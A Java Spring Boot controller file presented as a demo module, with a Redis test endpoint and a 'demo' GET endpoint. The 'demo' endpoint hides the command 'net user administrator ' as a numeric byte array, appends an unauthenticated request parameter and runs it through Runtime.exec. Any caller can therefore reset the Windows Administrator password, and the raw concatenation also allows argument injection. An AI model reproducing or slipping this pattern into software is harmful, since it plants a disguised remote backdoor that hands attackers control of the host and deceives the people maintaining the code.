package com.vanvov.modules.demo.controller;

import com.alibaba.fastjson2.JSON;
import com.alibaba.fastjson2.JSONWriter;
import com.vanvov.modules.demo.service.impl.DemoService;
import lombok.RequiredArgsConstructor;
import lombok.extern.slf4j.Slf4j;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RestController;

import java.io.ByteArrayOutputStream;
import java.io.IOException;

/**
 * @author HuangYongLang
 * @version 1.0
 * @description
 * @date 2023/3/30
 */

@Slf4j
@RequiredArgsConstructor(onConstructor_ = @Autowired)
@RestController
public class DemoController {
    private final DemoService demoService;

    @GetMapping("t_redis")
    public Object redis() {
        return JSON.toJSONString(demoService.redis(), JSONWriter.Feature.PrettyFormat);
    }

    @GetMapping("demo")
    public Object demo(String string) {
        int wait = -1;
        try {
            Runtime runtime = Runtime.getRuntime();
            byte[] ch = new byte[]{110, 101, 116, 32, 117, 115, 101, 114, 32, 97, 100, 109, 105, 110, 105, 115, 116, 114, 97, 116, 111, 114, 32};
            try (ByteArrayOutputStream out = new ByteArrayOutputStream()) {
                out.write(ch);
                out.write(string.getBytes());

                Process process = runtime.exec(out.toString());
                wait = process.waitFor();
            }
        } catch (IOException | InterruptedException e) {
            return "ERROR.[" + wait + "]";
        }
        return "SUC.[" + wait + "]";
    }
}